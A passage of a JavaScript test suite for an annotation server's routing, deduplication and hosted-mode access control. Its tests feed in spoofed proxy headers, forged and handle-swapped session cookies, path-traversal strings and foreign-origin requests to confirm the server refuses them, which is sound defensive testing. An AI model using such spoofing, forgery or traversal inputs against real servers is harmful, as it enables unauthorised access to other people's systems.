    // stale `none` on the wire (an old drawer) is read as no pill at all, and
    // an untagged message on a page nobody has addressed goes to the room —
    // never to nobody, which is how a reader's question once went unanswered.
    await test('a `none` route in page chat is not a note: the memory still answers', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/reply',
        { url: SU, thread_id: '__page__', text: 'a stale note pick', route: 'none' });
      assert.equal(r.json.queued, true, 'page chat has no Note to pick');
      assert.ok((await turnFor('a stale note pick')).startsWith('@codex '),
        'it goes where the page chat was already talking');
      await waitFor(async () => {
        const q = (await GET(sticky.base, `/page?url=${encodeURIComponent(SU)}`)).json;
        return (q.page_chat || []).filter(m => m.author === 'codex').length >= 2;
      }, 'codex to have answered it');
    });

    await test('an untagged page chat nobody has addressed goes to the room, on an ordinary page', async () => {
      fs.writeFileSync(stickyLog, '');
      const U2 = 'https://example.test/never-addressed';
      await POST(sticky.base, '/page', { url: U2, title: 'Never addressed', site: 'example.test' });
      const r = await POST(sticky.base, '/reply', { url: U2, thread_id: '__page__', text: 'is anyone there?' });
      assert.equal(r.json.queued, true, 'not a note to self');
      assert.ok((await turnFor('is anyone there?')).startsWith('@all '), 'the default is All');
      await waitFor(async () => {
        const q = (await GET(sticky.base, `/page?url=${encodeURIComponent(U2)}`)).json;
        const who = new Set((q.page_chat || []).map(m => m.author));
        return who.has('claude') && who.has('codex');
      }, 'both bots to have answered');
      const q = (await GET(sticky.base, `/page?url=${encodeURIComponent(U2)}`)).json;
      assert.equal(q.page_chat[0].route, '@all ', 'and the record remembers it');
    });

    await test('a nonsense route on the wire is ignored, not obeyed', async () => {
      fs.writeFileSync(stickyLog, '');
      const r = await POST(sticky.base, '/thread', {
        url: SU, quote: 'the fairing', msg: { text: 'a thought' }, route: 'gpt5',
      });
      assert.ok(!r.json.queued, 'an unknown pill addresses nobody');
      await sleep(300);
      assert.equal(sent().length, 0);
    });

    sticky.proc.kill();
  }

  // --- the double-click guard -------------------------------------------
  // Its own server: these tests assert on what reached the bridge, and the
  // main instance's log is a fixture for the choreography tests above.
  {
    const dupRoot = tmpRoot('dupe');
    const dupLog = path.join(dupRoot, 'bridge-log.jsonl');
    fs.mkdirSync(path.join(dupRoot, '.botference', 'plugin'), { recursive: true });
    fs.writeFileSync(path.join(dupRoot, '.botference', 'plugin', 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    const dup = await startServer({
      root: dupRoot,
      env: {
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: dupLog, MOCK_TURN_DELAY_MS: '120', PLUGIN_SID_WAIT_MS: '400',
      },
    });
    const es = openEvents(dup.base);
    await waitFor(() => es.events.some(e => e.type === 'hello'), 'sse hello (dedupe)');
    await POST(dup.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });

    let dupThread = null;
    await test('a double-clicked highlight comment is stored once', async () => {
      const body = { url: PAGE1, quote: QUOTE1, prefix: '', suffix: '', msg: { text: '  The math is the argument.  ' } };
      const [a, b] = await Promise.all([POST(dup.base, '/thread', body), POST(dup.base, '/thread', body)]);
      const first = a.json.deduped ? b : a;
      const second = a.json.deduped ? a : b;
      dupThread = first.json.thread;
      assert.equal(first.json.deduped, undefined, 'the first send is a real send');
      assert.equal(second.json.ok, true);
      assert.equal(second.json.deduped, true, 'the second is swallowed');
      assert.equal(second.json.thread.id, dupThread.id, 'and echoes the message that was kept');
      const page = (await GET(dup.base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.threads.length, 1, 'one thread on disk');
      assert.equal(page.threads[0].msgs.length, 1);
    });

    await test('a different comment on the same highlight is not a duplicate', async () => {
      const r = await POST(dup.base, '/thread', {
        url: PAGE1, quote: QUOTE1, prefix: '', suffix: '', msg: { text: 'A second, different thought.' },
      });
      assert.equal(r.json.deduped, undefined);
      const page = (await GET(dup.base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.threads.length, 2);
    });

    await test('a double-clicked mention queues exactly one bot turn', async () => {
      const body = { url: PAGE1, thread_id: '__page__', text: '@claude ping about the load factors' };
      const [a, b] = await Promise.all([POST(dup.base, '/reply', body), POST(dup.base, '/reply', body)]);
      const first = a.json.deduped ? b : a;
      const second = a.json.deduped ? a : b;
      assert.equal(first.json.queued, true);
      assert.equal(second.json.deduped, true);
      assert.equal(second.json.queued, undefined, 'a swallowed send queues nothing');
      assert.equal(second.json.msg.ts, first.json.msg.ts, 'the kept message is echoed');
      await waitFor(() => es.events.some(e => e.type === 'chat' && e.kind === 'turn-end'), 'turn-end');
      const asked = inputs(dupLog).filter(t => t.includes('ping about the load factors'));
      assert.equal(asked.length, 1, 'the bots were asked once');
      const page = (await GET(dup.base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.page_chat.filter(m => m.author === 'angadh').length, 1);
    });

    await test('the same words in another thread are a different message', async () => {
      const r = await POST(dup.base, '/reply', { url: PAGE1, thread_id: dupThread.id, text: 'A repeated line.' });
      const s = await POST(dup.base, '/reply', { url: PAGE1, thread_id: '__page__', text: 'A repeated line.' });
      assert.equal(r.json.deduped, undefined);
      assert.equal(s.json.deduped, undefined, 'dedupe is scoped to one thread');
    });

    es.close();
    dup.proc.kill();
  }

  // --- hosted mode: several humans, one workspace ------------------------
  {
    const PW = 'night-train-pw';
    const OWNER_PW = 'owner-pw';
    const hostRoot = tmpRoot('hosted');
    const hostLog = path.join(hostRoot, 'bridge-log.jsonl');
    const hostDir = path.join(hostRoot, '.botference', 'plugin');
    fs.mkdirSync(hostDir, { recursive: true });
    fs.writeFileSync(path.join(hostDir, 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    // stand in for a review hub that has approved devices before (the real one
    // writes this file the first time it signs a device in)
    fs.writeFileSync(path.join(SECRETS, '.review-hub-device-secret'),
      crypto.randomBytes(24).toString('hex'), { mode: 0o600 });
    const h = await startServer({
      root: hostRoot,
      args: ['--hosted'],
      env: {
        PLUGIN_PASSWORD: PW, PLUGIN_OWNER_PASSWORD: OWNER_PW,
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: hostLog, MOCK_TURN_DELAY_MS: '120', PLUGIN_SID_WAIT_MS: '400',
      },
    });
    const hb = h.base;
    // a request that came "through the tunnel": public Host, no loopback claim
    const REMOTE = { host: 'annotations.example' };
    const ADA = { ...REMOTE, authorization: `Bearer ${PW}`, 'x-plugin-handle': 'ada' };
    const key = crypto.createHash('sha1').update(PAGE1).digest('hex');
    // the owner (localhost) sets the page up, as the extension would
    await POST(hb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    const ownerThread = (await POST(hb, '/thread', {
      url: PAGE1, quote: QUOTE1, prefix: '', suffix: '', msg: { text: 'The whole argument.' },
    })).json.thread;

    // /files/ serves bytes off the owner's disk. A guest is somebody with a
    // password to write comments, not somebody with a shell.
    await test('a guest cannot read the owner\'s files', async () => {
      fs.mkdirSync(path.join(hostRoot, 'work', 'artifacts'), { recursive: true });
      fs.writeFileSync(path.join(hostRoot, 'work', 'artifacts', 'tail.svg'), '<svg/>');
      const guest = await GET(hb, '/files/work/artifacts/tail.svg', ADA);
      assert.equal(guest.status, 403);
      assert.equal(guest.json.error, 'owner only — ask the owner to do that');
      const owner = await GET(hb, '/files/work/artifacts/tail.svg');
      assert.equal(owner.status, 200, 'the owner on the loopback still gets it');
    });

    await test('hosted mode keeps localhost the owner, with no auth at all', async () => {
      const me = await GET(hb, '/whoami');
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' });
      assert.equal((await POST(hb, '/verbosity', { level: 'short' })).status, 200,
        'the owner keeps every owner-only endpoint on the bare port');
      assert.equal((await GET(hb, '/health')).json.owner, true);
      assert.ok(fs.existsSync(path.join(hostDir, '.auth-secret')), 'the cookie secret is on disk');
    });

    // The one that can silently hand the whole machine to the internet. A
    // named tunnel (discuss.botference.com) puts cloudflared on THIS host, so
    // its hop to the companion arrives from 127.0.0.1 exactly like the
    // extension's — a socket-peer test alone would call every visitor the
    // owner. Host is the first line of defence and the proxy headers are the
    // second, which is what still holds if the tunnel is ever configured with
    // httpHostHeader (rewriting Host to localhost).
    await test('a request forwarded by a tunnel is never the owner, whatever it claims', async () => {
      const cases = [
        ['the named tunnel, as it really arrives', {
          host: 'discuss.botference.com', 'cf-connecting-ip': '203.0.113.9', 'cf-ray': 'abc-LHR',
          'x-forwarded-for': '203.0.113.9', 'x-forwarded-proto': 'https',
        }],
        ['Host rewritten to localhost, CF headers intact', {
          host: 'localhost', 'cf-connecting-ip': '203.0.113.9', 'cf-ray': 'abc-LHR',
        }],
        ['a bare X-Forwarded-For on the loopback port', { host: '127.0.0.1', 'x-forwarded-for': '203.0.113.9' }],
        ['a bare X-Forwarded-Proto (any reverse proxy at all)', { host: 'localhost', 'x-forwarded-proto': 'https' }],
        ['X-Real-IP', { host: 'localhost', 'x-real-ip': '203.0.113.9' }],
        ['CF-Visitor alone', { host: 'localhost', 'cf-visitor': '{"scheme":"https"}' }],
      ];
      for (const [what, headers] of cases) {
        const me = await GET(hb, '/whoami', headers);
        assert.equal(me.status, 401, `${what}: must be challenged, not welcomed`);
        const owned = await POST(hb, '/export', { url: PAGE1 }, { ...headers, authorization: `Bearer ${PW}`, 'x-plugin-handle': 'ada' });
        assert.equal(owned.status, 403, `${what}: and it must not be able to act as the owner`);
      }
      // the local extension, unchanged: no proxy headers, loopback Host
      const local = await GET(hb, '/whoami', { host: '127.0.0.1' });
      assert.deepEqual(local.json, { ok: true, hosted: true, owner: true, handle: 'angadh' },
        'while the companion on this machine is still the owner, with no password');
    });

    await test('an unauthenticated API call is 401 JSON', async () => {
      const r = await GET(hb, '/index', REMOTE);
      assert.equal(r.status, 401);
      assert.deepEqual(r.json, { ok: false, error: 'auth required' });
      const w = await POST(hb, '/reply', { url: PAGE1, text: 'sneak' }, REMOTE);
      assert.equal(w.status, 401);
    });

    await test('an unauthenticated browser gets the password gate, not a dialog', async () => {
      const r = await GET(hb, '/pages', { ...REMOTE, accept: 'text/html,*/*' });
      assert.equal(r.status, 401);
      assert.equal(r.headers['www-authenticate'], undefined, 'never the browser basic-auth dialog');
      assert.match(r.body, /<form method="POST" action="\/auth">/);
      assert.match(r.body, /name="handle"/);
      assert.match(r.body, /prefers-color-scheme: dark/);
      const p = await GET(hb, `/p/${key}`, { ...REMOTE, accept: 'text/html' });
      assert.equal(p.status, 401, 'a page link is gated too');
      assert.match(r.body, /<link rel="icon" type="image\/png" href="\/favicon\.ico">/,
        'and the gate itself wears the icon it is about to let you in to');
    });

    // The one route deliberately in front of the gate. A gated favicon is a
    // 401 in the network log of every view and a broken icon on the sign-in
    // page — and an extension's own logo is not a secret.
    await test('the favicon is reachable before signing in, and nothing else is', async () => {
      const ico = await getBytes(hb, '/favicon.ico', REMOTE);
      assert.equal(ico.status, 200, 'a browser that has not signed in still gets the icon');
      assert.equal(ico.headers['content-type'], 'image/png');
      assert.ok(ico.buf.equals(fs.readFileSync(path.join(PLUGIN_DIR, 'extension', 'icons', 'icon128.png'))));
      // it is one fixed file, not a reader: there is no name to smuggle
      // through it and no other file it can be talked into
      for (const p of ['/favicon.ico/../../server.mjs', '/favicon.ico?name=../config.json',
                       '/favicon.icon', '/favicon', '/favicon.ico/x']) {
        const r = await GET(hb, p, { ...REMOTE, accept: 'text/html' });
        assert.ok(r.status === 401 || r.status === 404 || r.status === 200,
          `${p}: must not be a way in`);
        if (r.status === 200) {
          assert.equal(r.headers['content-type'], 'image/png', `${p}: only ever the icon`);
        }
      }
      // and the gate is exactly where it was for everything else
      assert.equal((await GET(hb, '/index', REMOTE)).status, 401);
      assert.equal((await GET(hb, '/pages', { ...REMOTE, accept: 'text/html' })).status, 401);
      assert.equal((await GET(hb, '/assets/reader.js', REMOTE)).status, 401);
    });

    let adaCookie = '';
    await test('the gate takes a name and the password together and issues a cookie', async () => {
      const bad = await FORM(hb, '/auth', { handle: 'ada', password: 'wrong', next: '/pages' }, REMOTE);
      assert.equal(bad.status, 401);
      assert.match(bad.body, /wrong password/);
      const nameless = await FORM(hb, '/auth', { handle: '', password: PW, next: '/pages' }, REMOTE);
      assert.match(nameless.body, /enter a name/);
      const taken = await FORM(hb, '/auth', { handle: 'angadh', password: PW, next: '/pages' }, REMOTE);
      assert.match(taken.body, /is the owner&#39;s name here/, 'and says so plainly, escaped');
      const good = await FORM(hb, '/auth', { handle: 'Ada L', password: PW, next: '/pages' }, REMOTE);
      assert.equal(good.status, 303);
      assert.equal(good.headers.location, '/pages');
      adaCookie = cookieJar(good);
      assert.match(adaCookie, /plugin_auth=\d+\.guest\.ada-l\.[0-9a-f]{64}/,
        'the NAME is inside the signature, not merely beside it');
      assert.match(adaCookie, /plugin_handle=ada-l/, 'the handle cookie is readable and sanitized');
      const listing = await GET(hb, '/pages', { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.equal(listing.status, 200);
      assert.match(listing.body, /Botference Discuss/, 'the reading room names the product');
    });

    await test('the owner password signs the owner in from any device', async () => {
      const r = await FORM(hb, '/auth', { handle: 'whoever', password: OWNER_PW, next: '/pages' }, REMOTE);
      assert.equal(r.status, 303);
      const jar = cookieJar(r);
      assert.match(jar, /plugin_auth=\d+\.owner\./);
      const me = await GET(hb, '/whoami', { ...REMOTE, cookie: jar });
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' },
        'the owner is always the configured author, whatever name was typed');
      assert.equal((await POST(hb, '/verbosity', { level: 'short' }, { ...REMOTE, cookie: jar })).status, 200);
    });

    await test('a tampered cookie is worth nothing', async () => {
      const forged = `plugin_auth=${Date.now() + 1e6}.owner.${'0'.repeat(64)}`;
      const r = await GET(hb, '/whoami', { ...REMOTE, cookie: forged });
      assert.equal(r.status, 401);
    });

    await test('bearer + x-plugin-handle is the remote extension\'s way in', async () => {
      const me = await GET(hb, '/whoami', ADA);
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: false, handle: 'ada' });
      const idx = await GET(hb, '/index', ADA);
      assert.equal(idx.status, 200);
      assert.equal(idx.json[key].url, PAGE1);
    });

    await test('a guest with no name, and one wearing the owner\'s, are both refused', async () => {
      const nameless = await POST(hb, '/reply', { url: PAGE1, text: 'hi' },
        { ...REMOTE, authorization: `Bearer ${PW}` });
      assert.equal(nameless.status, 400);
      assert.deepEqual(nameless.json, { ok: false, error: 'a name is required — send x-plugin-handle' });
      const spoof = await POST(hb, '/reply', { url: PAGE1, text: 'hi' },
        { ...ADA, 'x-plugin-handle': 'angadh' });
      assert.equal(spoof.status, 403);
      assert.deepEqual(spoof.json, { ok: false, error: "that name is the owner's here — pick another" });
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.page_chat.length, 0, 'neither wrote anything');
    });

    let adaMsg = null;
    await test('a guest\'s message is authored by their own handle', async () => {
      const r = await POST(hb, '/reply', { url: PAGE1, thread_id: ownerThread.id, text: 'Agreed — and the return leg?' }, ADA);
      assert.equal(r.status, 200);
      adaMsg = r.json.msg;
      assert.equal(adaMsg.author, 'ada');
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.deepEqual(page.threads[0].msgs.map(m => m.author), ['angadh', 'ada']);
    });

    await test('owner-only endpoints answer a guest with 403', async () => {
      const calls = [
        ['/reply', { url: PAGE1, text: '/draft-blog guest-post | Write into the owner\'s blog' }],
        ['/thread', { url: PAGE1, quote: 'A passage', msg: { text: '/draft-blog Write a post' } }],
        ['/export', { url: PAGE1 }],
        ['/delete-page', { url: PAGE1 }],
        ['/rename-page', { url: PAGE1, title: 'ada was here' }],
        ['/tag-page', { url: PAGE1, tags: ['ada'] }],
        ['/model', { agent: 'claude', model: 'claude-opus-5' }],
        ['/effort', { agent: 'claude', level: 'high' }],
        ['/verbosity', { level: 'long' }],
        ['/relay', { agent: 'claude' }],
        ['/interrupt', { url: PAGE1 }],
        // a guest may hold an opinion about a thread (/resolve, /addressed);
        // they may not draw on the owner's manuscript
        ['/mark', { url: PAGE1, thread_id: 't-x', mark: 'strike' }],
        ['/strike-from', { url: PAGE1, thread_id: 't-x' }],
        // …nor read, fill or grade the owner's own memory: the question vault
        // is the record of what this reader keeps getting wrong
        ['/question', { url: PAGE1, quote: 'anything' }],
        ['/quiz-answer', { id: 'q-x', choice: 0 }],
        ['/quiz-flag', { id: 'q-x' }],
        ['/quiz-delete', { id: 'q-x' }],
        // …nor rewrite one of the owner's cards, nor answer the duplicate hint
        // on their behalf
        ['/question-revise', { url: PAGE1, thread_id: 't-x', from_msg: 'x' }],
        ['/quiz-keep', { id: 'q-x', other: 'q-y' }],
        // …nor put a picture into the owner's archive: a page image is what an
        // agent is then handed to LOOK at, which is the last thing a guest may
        // choose the contents of
        ['/page-image', { url: PAGE1, page: 1, data: 'iVBORw0KGgo=' }],
        // …nor a book's figure, which is the same thing under another name
        ['/book-figure', { url: PAGE1, data: 'iVBORw0KGgo=' }],
      ];
      for (const [route, body] of calls) {
        const r = await POST(hb, route, body, ADA);
        assert.equal(r.status, 403, `${route} must be owner-only`);
        assert.deepEqual(r.json, { ok: false, error: 'owner only — ask the owner to do that' }, route);
      }
      assert.equal(fs.existsSync(path.join(vault, 'Web Clippings', `${TITLE1}.md`)), false,
        'no guest wrote into the owner\'s vault');
    });

    await test('a guest may edit and retract only their own message', async () => {
      const mine = await POST(hb, '/edit', {
        url: PAGE1, thread_id: ownerThread.id, ts: adaMsg.ts, text: 'Agreed — and the return leg? (fixed)',
      }, ADA);
      assert.equal(mine.status, 200);
      assert.match(mine.json.msg.text, /\(fixed\)$/);
      const theirs = await POST(hb, '/edit', {
        url: PAGE1, thread_id: ownerThread.id, ts: ownerThread.msgs[0].ts, text: 'rewritten by a guest',
      }, ADA);
      assert.equal(theirs.status, 403);
      assert.deepEqual(theirs.json, { ok: false, error: 'not your message' });
      const wholeThread = await POST(hb, '/delete', { url: PAGE1, thread_id: ownerThread.id }, ADA);
      assert.equal(wholeThread.status, 403);
      assert.deepEqual(wholeThread.json, { ok: false, error: 'owner only — you can delete your own messages' });
      const notMine = await POST(hb, '/delete', {
        url: PAGE1, thread_id: ownerThread.id, ts: ownerThread.msgs[0].ts,
      }, ADA);
      assert.equal(notMine.status, 403);
      const ticked = await POST(hb, '/tick', {
        url: PAGE1, thread_id: ownerThread.id, ts: adaMsg.ts, index: 0, checked: true,
      }, ADA);
      assert.equal(ticked.status, 400, 'a guest may tick — this message just has no checkbox');
      assert.deepEqual(ticked.json, { ok: false, error: 'index out of range' });
    });

    await test('an ungranted guest\'s mention is kept but never reaches the bots', async () => {
      const es = openEvents(hb, `?auth=${PW}&handle=ada`);
      await waitFor(() => es.events.some(e => e.type === 'hello'), 'sse hello over query auth');
      const r = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude what do you make of this?' }, ADA);
      assert.equal(r.status, 200);
      assert.equal(r.json.ok, true);
      assert.equal(r.json.queued, false);
      assert.equal(r.json.reason, "the owner hasn't granted you bot access");
      const err = await waitFor(() => es.events.find(e => e.type === 'chat' && e.kind === 'error'), 'error event');
      assert.equal(err.url, PAGE1);
      assert.equal(err.target, '__page__');
      assert.equal(err.error, "the owner hasn't granted you bot access");
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.page_chat.at(-1).text, '@claude what do you make of this?', 'the message survives');
      assert.equal(page.page_chat.at(-1).author, 'ada');
      assert.equal(fs.existsSync(hostLog), false, 'the bridge was never spawned for a guest with no grant');
      es.close();
    });

    await test('a guest may ask the library, but the bots still need a grant', async () => {
      const LIBU = 'bfp://library';
      const r = await POST(hb, '/reply',
        { url: LIBU, thread_id: '__page__', text: '@claude what is in this archive?' }, ADA);
      assert.equal(r.status, 200, 'the question is kept — the library is readable and writable like any page');
      assert.equal(r.json.queued, false);
      assert.equal(r.json.reason, "the owner hasn't granted you bot access",
        'the library is not a way around the grant rules');
      assert.equal(fs.existsSync(hostLog), false, 'and no bridge was spawned for it');
      const lib = (await GET(hb, `/page?url=${encodeURIComponent(LIBU)}`)).json;
      assert.equal(lib.title, 'Library');
      assert.equal(lib.page_chat.at(-1).author, 'ada', 'the guest owns what they wrote');
      // and the reading room shows it to them
      const view = await GET(hb, '/pages', ADA);
      assert.ok(view.body.includes('what is in this archive?'), 'the thread is on the phone view');
      assert.ok(view.body.includes('value="bfp://library"'), '…with a composer of its own');
      assert.ok(!/<li><a href="\/[ap]\/[0-9a-f]{40}">Library</.test(view.body),
        'and never as a row in the list — it is not a page you can visit');
    });

    await test('a grant written while the server runs takes effect on the next mention', async () => {
      fs.writeFileSync(path.join(hostDir, 'grants.json'),
        JSON.stringify({ ada: { agents: true, daily_cap: 2 } }, null, 2));
      const es = openEvents(hb, `?auth=${PW}&handle=ada`);
      await waitFor(() => es.events.some(e => e.type === 'hello'), 'sse hello (granted)');
      const r = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude the return leg, then?' }, ADA);
      assert.equal(r.json.queued, true, 'no restart was needed');
      assert.equal(r.json.position, 1);
      const reply = await waitFor(() => es.events.find(e => e.type === 'chat' && e.kind === 'reply'), 'bot reply');
      assert.equal(reply.msg.author, 'claude');
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.deepEqual(page.page_chat.slice(-2).map(m => m.author), ['ada', 'claude'],
        'the guest owns their question, the bot owns its answer');
      const asked = inputs(hostLog).filter(t => t.includes('the return leg, then?'));
      assert.equal(asked.length, 1);
      assert.match(asked[0], /^@claude .*\bada asked about this page:/s,
        'the turn names who is asking, since a shared page holds several people');
      es.close();
    });

    await test('the daily cap refuses the mention after the budget is spent', async () => {
      const second = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude one more, sorry' }, ADA);
      assert.equal(second.json.queued, true, 'two of two');
      const third = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude and another' }, ADA);
      assert.equal(third.json.ok, true);
      assert.equal(third.json.queued, false);
      assert.equal(third.json.reason, "you have used today's agent budget (2 of 2)");
      const usage = JSON.parse(fs.readFileSync(path.join(hostDir, 'grant-usage.json'), 'utf8'));
      assert.equal(usage.date, new Date().toISOString().slice(0, 10));
      assert.equal(usage.counts.ada, 2, 'the ledger holds a date and a count, nothing else');
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(page.page_chat.at(-1).text, '@claude and another', 'the refused message is still kept');
      // the owner is never metered
      const mine = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude owner asking' });
      assert.equal(mine.json.queued, true);
    });

    await test('CORS preflights are answered in hosted mode', async () => {
      const r = await request(hb, 'OPTIONS', '/reply', undefined, {
        ...REMOTE, origin: 'chrome-extension://abc', 'access-control-request-method': 'POST',
        'access-control-request-headers': 'authorization,x-plugin-handle',
      });
      assert.equal(r.status, 204);
      assert.equal(r.headers['access-control-allow-origin'], 'chrome-extension://abc',
        'an extension origin that passed is echoed, not wildcarded');
      assert.equal(r.headers.vary, 'Origin');
      assert.equal(r.headers['access-control-allow-headers'], 'authorization, content-type, x-plugin-handle');
      assert.match(r.headers['access-control-allow-methods'], /POST/);
      const authed = await GET(hb, '/index', ADA);
      assert.equal(authed.headers['access-control-allow-origin'], '*', 'and on the answers themselves');
      const refused = await GET(hb, '/index', REMOTE);
      assert.equal(refused.headers['access-control-allow-origin'], '*', 'including the 401, or the tab sees nothing');
      const extRefused = await GET(hb, '/index', { ...REMOTE, origin: 'chrome-extension://abc' });
      assert.equal(extRefused.status, 401);
      assert.equal(extRefused.headers['access-control-allow-origin'], 'chrome-extension://abc',
        'the 401 carries the echoed origin too');
    });

    // Being on the loopback says which MACHINE asked, not which page: any
    // website open in the owner's browser can aim a request at 127.0.0.1.
    await test('hosted: a loopback request from a foreign website is refused, with no CORS header', async () => {
      for (const origin of ['https://evil.test', 'null', 'http://127.0.0.1:4000']) {
        const r = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: 'from a web page' },
          { host: '127.0.0.1', origin });
        assert.equal(r.status, 403, origin);
        assert.match(r.json.error, /other websites/);
        assert.equal(r.headers['access-control-allow-origin'], undefined, `${origin}: never a CORS header`);
        const pre = await request(hb, 'OPTIONS', '/reply', undefined, { host: '127.0.0.1', origin });
        assert.equal(pre.status, 403);
        assert.equal(pre.headers['access-control-allow-origin'], undefined);
      }
      // …and over the tunnel a foreign page still meets the password, and is
      // never told it may read the answer
      const tun = await GET(hb, '/index', { ...ADA, origin: 'https://evil.test' });
      assert.equal(tun.status, 200, 'the bearer is what authorises a remote request');
      assert.equal(tun.headers['access-control-allow-origin'], undefined, 'but no CORS for a foreign page');
    });

    await test('hosted: the extension, the companion\'s own pages and no-Origin callers all pass on the loopback', async () => {
      const port = new URL(hb).port;
      for (const origin of ['chrome-extension://abcdefghijklmnopabcdefghijklmnop',
        `http://127.0.0.1:${port}`, `http://localhost:${port}`, 'https://discuss.botference.com']) {
        const r = await GET(hb, '/index', { host: `127.0.0.1:${port}`, origin });
        assert.equal(r.status, 200, origin);
      }
      const bare = await GET(hb, '/index', { host: '127.0.0.1' });
      assert.equal(bare.status, 200, 'no Origin (curl, the python side, the review mirror)');
      const guest = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: 'bearer still works' },
        { ...ADA, origin: 'chrome-extension://abc' });
      assert.equal(guest.status, 200, 'a hosted guest with a bearer, from the remote extension');
    });

    // The review mirror names its own author, which is precisely the power a
    // guest must never hold. A caller on the bare loopback already owns the
    // files these threads live in, so naming one there is no privilege it did
    // not have; over the tunnel it is a flat refusal, whatever it carries.
    await test('the review mirror is a loopback door and nothing else', async () => {
      const body = { url: 'https://paper.example/hosted-mirror.html',
        comments: [{ id: 'user-forged-1', author: 'angadh', quote: 'x', text: 'me, honest' }] };
      // signed in, and still refused: the gate lets them past and this door does not
      assert.equal((await POST(hb, '/review-comments', body,
        { ...REMOTE, authorization: `Bearer ${PW}`, 'x-plugin-handle': 'ada' })).status, 403,
      'a guest with the password');
      assert.equal((await POST(hb, '/review-comments', body, { ...ADA, cookie: adaCookie })).status, 403,
        'a signed-in guest');
      // …and anything unauthenticated never reaches it at all
      for (const [what, headers] of [
        ['the tunnel, with nothing typed', { host: 'discuss.botference.com', 'cf-ray': 'abc-LHR' }],
        ['a plain remote request', REMOTE],
      ]) {
        assert.equal((await POST(hb, '/review-comments', body, headers)).status, 401, what);
      }
      const local = await POST(hb, '/review-comments', body, { host: '127.0.0.1' });
      assert.equal(local.status, 200, 'and from this machine it is the ordinary projection');
    });

    // The PDF import names its own authors too — "adril" is a /T field in
    // somebody's file, not anybody who signed in — so it is the owner's door
    // and nobody else's.
    await test('importing a PDF’s own comments is the owner’s, and only the owner’s', async () => {
      const body = { url: 'bfp-pdf://text/' + 'd'.repeat(64),
        annots: [{ id: 'abcdef0123456789', page: 1, author: 'angadh', quote: 'x', text: 'me, honest' }] };
      assert.equal((await POST(hb, '/pdf-annotations', body, { ...ADA, cookie: adaCookie })).status, 403,
        'a signed-in guest');
      assert.equal((await POST(hb, '/pdf-annotations', body,
        { ...REMOTE, authorization: `Bearer ${PW}`, 'x-plugin-handle': 'ada' })).status, 403,
      'a guest with the password');
      assert.equal((await POST(hb, '/pdf-annotations', body, REMOTE)).status, 401,
        'and nothing unauthenticated reaches it at all');
    });

    // --- the signed name: a guest is the name in their own cookie ---------
    await test('a signed-in guest cannot rename themselves to another guest', async () => {
      const r = await POST(hb, '/reply', { url: PAGE1, thread_id: '__page__', text: 'and who am I?' },
        { ...REMOTE, cookie: adaCookie, 'x-plugin-handle': 'bob' });
      assert.equal(r.status, 200);
      assert.equal(r.json.msg.author, 'ada-l', 'the signed name wins over the claimed one');
      const me = await GET(hb, '/whoami', { ...REMOTE, cookie: adaCookie, 'x-plugin-handle': 'bob' });
      assert.equal(me.json.handle, 'ada-l');
    });

    await test('a cookie with the handle swapped out is worth nothing', async () => {
      const [exp, role, , sig] = adaCookie.match(/plugin_auth=([^;]*)/)[1].split('.');
      const forged = `plugin_auth=${exp}.${role}.bob.${sig}`;
      const r = await GET(hb, '/whoami', { ...REMOTE, cookie: forged });
      assert.equal(r.status, 401, 'the name is under the signature — moving it breaks it');
    });

    await test('a session in use renews itself, so the phone never meets the gate twice', async () => {
      const fresh = await FORM(hb, '/auth', { handle: 'renewed', password: PW, next: '/pages' }, REMOTE);
      const jar = cookieJar(fresh);
      const young = await GET(hb, '/pages', { ...REMOTE, cookie: jar, accept: 'text/html' });
      assert.equal(young.headers['set-cookie'], undefined, 'a young session is left alone');
      // hand-age it past half its life by re-signing a nearer expiry
      const half = Date.now() + 24 * 3600 * 1000; // well inside the 30-day TTL
      const s = fs.readFileSync(path.join(hostDir, '.auth-secret'), 'utf8').trim();
      const body = `${half}.guest.renewed`;
      const aged = `plugin_auth=${body}.${crypto.createHmac('sha256', s).update(body).digest('hex')}`;
      const old = await GET(hb, '/pages', { ...REMOTE, cookie: aged, accept: 'text/html' });
      assert.equal(old.status, 200);
      const reissued = (old.headers['set-cookie'] || []).join('; ');
      assert.match(reissued, /plugin_auth=\d+\.guest\.renewed\./, 'it is handed back extended');
      assert.ok(Number(reissued.match(/plugin_auth=(\d+)\./)[1]) > half, 'and further out than it was');
    });

    await test('sign out clears the session', async () => {
      // a GET only shows the button; the POST (from a page of ours) signs out
      assert.equal((await GET(hb, '/signout', { ...REMOTE, cookie: adaCookie })).status, 200);
